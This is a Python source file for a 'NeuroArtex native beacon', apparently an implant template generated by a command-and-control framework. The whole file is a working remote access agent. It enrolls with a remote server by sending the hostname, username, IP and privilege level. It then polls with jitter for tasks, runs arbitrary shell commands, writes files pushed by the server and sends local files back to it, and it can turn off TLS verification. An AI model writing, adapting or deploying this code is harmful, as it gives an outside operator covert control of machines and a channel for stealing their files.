#!/usr/bin/env python3
"""NeuroArtex native beacon.

This file is generated with an embedded configuration by the NativeAdapter.
It enrolls with the NeuroArtex server, polls for tasks, executes them and
reports the results. It uses only the Python standard library.
"""
import base64
import getpass
import json
import os
import platform
import random
import socket
import subprocess
import sys
import time
import urllib.error
import urllib.request

CONFIG = __BEACON_CONFIG__
API_PREFIX = "/api/neuroartex/beacon"


def _ssl_context():
    if str(CONFIG.get("verify_tls", True)).lower() in ("0", "false", "no"):
        import ssl
        return ssl._create_unverified_context()
    return None


def _request(method, path, payload=None, token=None, timeout=30):
    url = CONFIG["base_url"].rstrip("/") + path
    data = None
    headers = {"Accept": "application/json", "User-Agent": CONFIG.get("user_agent", "artex-beacon/1.0")}
    if payload is not None:
        data = json.dumps(payload).encode("utf-8")
        headers["Content-Type"] = "application/json"
    if token:
        headers["Authorization"] = "Bearer " + token
    req = urllib.request.Request(url, data=data, method=method, headers=headers)
    with urllib.request.urlopen(req, timeout=timeout, context=_ssl_context()) as resp:
        raw = resp.read().decode("utf-8", "replace")
        return json.loads(raw) if raw.strip() else {}


def _local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            host = CONFIG["base_url"].split("://", 1)[-1].split("/", 1)[0].split(":", 1)[0]
            s.connect((host, 80))
            return s.getsockname()[0]
        finally:
            s.close()
    except Exception:
        try:
            return socket.gethostbyname(socket.gethostname())
        except Exception:
            return ""


def _integrity():
    try:
        if os.name == "nt":
            import ctypes
            return "high" if ctypes.windll.shell32.IsUserAnAdmin() else "medium"
        if hasattr(os, "geteuid") and os.geteuid() == 0:
            return "system"
    except Exception:
        pass
    return "medium"


def _info():
    system = platform.system().lower()
    if system == "darwin":
        system = "macos"
    return {
        "hostname": socket.gethostname(),
        "username": getpass.getuser(),
        "ip": _local_ip(),
        "os": system,
        "arch": platform.machine(),
        "pid": os.getpid(),
        "integrity": _integrity(),
        "metadata": {"python": platform.python_version(), "cwd": os.getcwd(), "platform": platform.platform()},
    }


def _clamp_output(text):
    if text is None:
        return ""
    if len(text) > 4000000:
        return text[:2000000] + "\n...[truncated]...\n" + text[-2000000:]
    return text


def _run_task(task):
    kind = task.get("kind", "")
    result = {"task_id": task.get("id", ""), "ok": False}
    if kind == "execute":
        try:
            proc = subprocess.run(
                task.get("command", ""), shell=True, capture_output=True, text=True, timeout=300
            )
            out = (proc.stdout or "") + (proc.stderr or "")
            result.update({"ok": True, "output": _clamp_output(out), "exit_code": proc.returncode})
        except subprocess.TimeoutExpired as exc:
            out = (exc.stdout or b"") if isinstance(exc.stdout, bytes) else (exc.stdout or "")
            if isinstance(out, bytes):
                out = out.decode("utf-8", "replace")
            result.update({"ok": False, "output": _clamp_output(out), "error": "command timed out"})
        except Exception as exc:
            result.update({"ok": False, "error": str(exc)})
    elif kind == "upload":
        try:
            raw = base64.b64decode(task.get("content_b64", ""))
            remote = task.get("remote", "")
            if not remote:
                raise ValueError("remote path is required")
            parent = os.path.dirname(remote)
            if parent:
                os.makedirs(parent, exist_ok=True)
            with open(remote, "wb") as fh:
                fh.write(raw)
            result.update({"ok": True, "output": "uploaded %d bytes to %s" % (len(raw), remote)})
        except Exception as exc:
            result.update({"ok": False, "error": str(exc)})
    elif kind == "download":
        try:
            remote = task.get("remote", "")
            if not remote:
                raise ValueError("remote path is required")
            with open(remote, "rb") as fh:
                raw = fh.read(20 * 1024 * 1024 + 1)
            if len(raw) > 20 * 1024 * 1024:
                raise ValueError("file exceeds 20 MiB download limit")
            result.update({"ok": True, "content_b64": base64.b64encode(raw).decode("ascii"), "output": "downloaded %d bytes" % len(raw)})
        except Exception as exc:
            result.update({"ok": False, "error": str(exc)})
    elif kind == "kill":
        result.update({"ok": True, "output": "shutdown acknowledged"})
    else:
        result.update({"ok": False, "error": "unsupported task kind: %s" % kind})
    return result


def main(argv=None):
    once = "--once" in (argv if argv is not None else sys.argv[1:])
    info = _info()
    info["profile_id"] = CONFIG.get("profile_id", "")
    try:
        enrolled = _request("POST", API_PREFIX + "/enroll", info, token=CONFIG["beacon_key"])
    except Exception as exc:
        print("enroll failed: %s" % exc, file=sys.stderr)
        return 1
    session_id = enrolled["session_id"]
    session_token = enrolled["session_token"]
    sleep = int(enrolled.get("sleep") or CONFIG.get("sleep") or 5)
    jitter = int(enrolled.get("jitter") if enrolled.get("jitter") is not None else CONFIG.get("jitter", 10))
    stop = False
    while not stop:
        try:
            checked = _request("POST", "%s/%s/checkin" % (API_PREFIX, session_id), _info(), token=session_token)
        except urllib.error.HTTPError as exc:
            if exc.code in (401, 404, 410):
                print("session rejected (%s)" % exc.code, file=sys.stderr)
                return 0
            time.sleep(min(30, max(1, sleep)))
            if once:
                return 1
            continue
        except Exception:
            time.sleep(min(30, max(1, sleep)))
            if once:
                return 1
            continue
        sleep = int(checked.get("sleep") or sleep or 5)
        jitter = int(checked.get("jitter") if checked.get("jitter") is not None else jitter)
        for task in checked.get("tasks") or []:
            result = _run_task(task)
            try:
                _request("POST", "%s/%s/result" % (API_PREFIX, session_id), result, token=session_token)
            except Exception as exc:
                print("result post failed: %s" % exc, file=sys.stderr)
            if task.get("kind") == "kill" and result.get("ok"):
                stop = True
                break
        if once:
            break
        delay = max(1.0, float(sleep))
        if jitter > 0:
            delay = delay * (1.0 + random.uniform(-jitter, jitter) / 100.0)
        time.sleep(max(0.5, delay))
    return 0


if __name__ == "__main__":
    sys.exit(main())
